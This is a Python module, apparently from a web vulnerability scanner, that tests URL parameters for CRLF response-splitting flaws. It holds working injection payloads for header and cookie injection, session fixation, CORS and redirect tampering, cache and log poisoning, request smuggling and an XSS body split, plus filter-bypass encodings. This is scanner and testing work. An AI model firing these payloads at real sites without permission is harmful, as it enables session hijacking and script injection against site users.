from __future__ import annotations

import re
from urllib.parse import parse_qsl, urlsplit

from . import params, payloads

SEVERITY = {
    "crlf-header": "high",
    "crlf-setcookie": "high",
    "crlf-body": "high",
    "crlf-xfo": "high",
    "crlf-cors": "high",
    "crlf-location": "high",
    "crlf-sessionfix": "high",
    "crlf-cache": "medium",
    "crlf-logpoison": "medium",
    "crlf-smuggling": "medium",
    "crlf-encoded": "high",
}

HOW = {
    "crlf-cache": "crlf-cache-signal",
    "crlf-logpoison": "crlf-logpoison-signal",
    "crlf-smuggling": "crlf-smuggling-signal",
    "crlf-encoded": "crlf-encoded-bypass",
}

MANUAL = ("crlf-cache", "crlf-logpoison", "crlf-smuggling")

CRLF_ENCODINGS = (
    "%0d%0a", "%0a", "%0d", "%0a%0d", "%23%0d%0a", "%0d%0a%09", "%0d%0a%20",
    "%25%30a", "%25%30%61", "%250d%250a",
    "%u000d%u000a", "%u000a", "%E5%98%8A%E5%98%8D", "%E5%98%8D%E5%98%8A",
    "%c0%8d%c0%8a", "%c0%8a", "%e5%98%8a",
)


def encoded_vectors(marker):
    cookie = "enc-" + marker
    return [("crlf-encoded", enc + "Set-Cookie:" + cookie + "=1", None, cookie)
            for enc in CRLF_ENCODINGS]


def vectors(marker):
    tag = "<svg onload=alert(1)>"
    hname = "x-xpars-" + marker
    cookie = "xpars-" + marker
    sess = "sess-" + marker
    xfo = "x-xpars-xfo-" + marker
    cors = "x-xpars-cors-" + marker
    loc = "x-xpars-loc-" + marker
    cache = "x-xpars-cache-" + marker
    logp = "x-xpars-log-" + marker
    smug = "x-xpars-smug-" + marker
    return [
        ("crlf-header", "\r\n" + hname + ": 1", hname, None),
        ("crlf-setcookie", "\r\nSet-Cookie: " + cookie + "=1", None, cookie),
        ("crlf-body", "\r\nContent-Type: text/html\r\n\r\n" + marker + tag, None, None),
        ("crlf-xfo", "\r\nX-Frame-Options: ALLOWALL\r\n" + xfo + ": 1", xfo, None),
        ("crlf-cors", "\r\nAccess-Control-Allow-Origin: https://xpars-" + marker
         + ".invalid\r\n" + cors + ": 1", cors, None),
        ("crlf-location", "\r\nLocation: https://xpars-" + marker + ".invalid/\r\n"
         + loc + ": 1", loc, None),
        ("crlf-sessionfix", "\r\nSet-Cookie: PHPSESSID=" + sess, None, sess),
        ("crlf-cache", "\r\nCache-Control: public, max-age=31536000\r\n" + cache
         + ": 1", cache, None),
        ("crlf-logpoison", "\r\n[INFO] " + marker + " probe\r\n" + logp + ": 1",
         logp, None),
        ("crlf-smuggling", "\r\nTransfer-Encoding: chunked\r\n" + smug + ": 1",
         smug, None),
    ]


def evaluate(context, hdr_name, cookie_name, marker, resp_headers, body):
    hl = {}
    try:
        for k, v in (resp_headers or {}).items():
            hl[k.lower()] = str(v).lower()
    except Exception:
        pass
    if hdr_name is not None:
        if hdr_name.lower() in hl:
            return "header injected: " + hdr_name
        return None
    if cookie_name is not None:
        ck = re.escape(cookie_name.lower())
        if re.search(r"(?:^|,)\s*(?:%s=|[^=;,\s]+=%s(?:[;,\s]|$))" % (ck, ck),
                     hl.get("set-cookie", "")):
            return "set-cookie injected: " + cookie_name
        return None
    b = body or ""
    if marker in b and "<svg onload=alert(1)>" in b \
            and "content-type: text/html" not in b.lower():
        return "body split reflected marker"
    return None


QUICK_ENCODINGS = ("%0a", "%0d", "%E5%98%8A%E5%98%8D")


def _length_first(resp, key):
    try:
        keys = [k.lower() for k in resp.raw.headers.keys()]
    except Exception:
        return False
    key = (key or "").lower()
    if "content-length" not in keys or key not in keys:
        return False
    return keys.index("content-length") < keys.index(key)


def scan_crlf(client, url, only=None, quick=False):
    out = []
    for name in params.injectable(url):
        if only is not None and name not in only:
            continue
        mk = payloads.marker()
        seen = set()
        body_sep = None
        own_length = True
        orig = _orig(url, name)
        for context, value, hdr_name, cookie_name in vectors(mk):
            if context in seen:
                continue
            if quick and context != "crlf-header":
                continue
            try:
                resp = client.get(params.set_param(url, name, value))
            except Exception:
                continue
            try:
                body = resp.text
            except Exception:
                body = ""
            ev = evaluate(context, hdr_name, cookie_name, mk, resp.headers, body)
            if not ev:
                continue
            seen.add(context)
            if context == "crlf-header":
                body_sep = "%0d%0a"
                own_length = not _length_first(resp, hdr_name)
            if context in MANUAL:
                ev = ev + " (verify manually)"
            out.append({
                "url": url,
                "param": name,
                "method": "CRLF",
                "context": context,
                "status": getattr(resp, "status_code", 0),
                "payload": value.replace("\r", "\\r").replace("\n", "\\n"),
                "working_payloads": [],
                "evidence": ev,
                "severity": SEVERITY.get(context, "high"),
                "how": HOW.get(context, "crlf-injection"),
                "verified": False,
            })
        for context, raw, hdr_name, cookie_name in encoded_vectors(mk):
            if "crlf-encoded" in seen or (quick and body_sep):
                break
            if quick and not raw.startswith(tuple(e + "Set-Cookie" for e in QUICK_ENCODINGS)):
                continue
            try:
                resp = client.get(params.set_param_raw(url, name, raw))
            except Exception:
                continue
            try:
                body = resp.text
            except Exception:
                body = ""
            ev = evaluate(context, hdr_name, cookie_name, mk, resp.headers, body)
            if not ev:
                continue
            seen.add(context)
            if body_sep is None:
                body_sep = raw[:raw.find("Set-Cookie:")]
                own_length = not _length_first(resp, "set-cookie")
            out.append({
                "url": url,
                "param": name,
                "method": "CRLF",
                "context": context,
                "status": getattr(resp, "status_code", 0),
                "payload": raw,
                "working_payloads": [],
                "evidence": ev + " (encoding bypass)",
                "severity": SEVERITY.get(context, "high"),
                "how": HOW.get(context, "crlf-injection"),
                "verified": False,
            })
        if body_sep:
            out.append({
                "url": url,
                "param": name,
                "method": "GET",
                "context": "html",
                "contexts": ["html"],
                "char_map": "",
                "status": 200,
                "payload": "<svg onload=alert(1)>",
                "working_payloads": [],
                "transport": {"k": "crlf", "sep": body_sep, "pre": orig, "cl": own_length},
                "evidence": "yanit basligina satir sonu yazilabiliyor",
                "severity": "high",
                "how": "crlf-body",
                "verified": False,
            })
    return out


def _orig(url, name):
    try:
        for k, v in parse_qsl(urlsplit(url).query, keep_blank_values=True):
            if k == name:
                return v
    except Exception:
        pass
    return ""
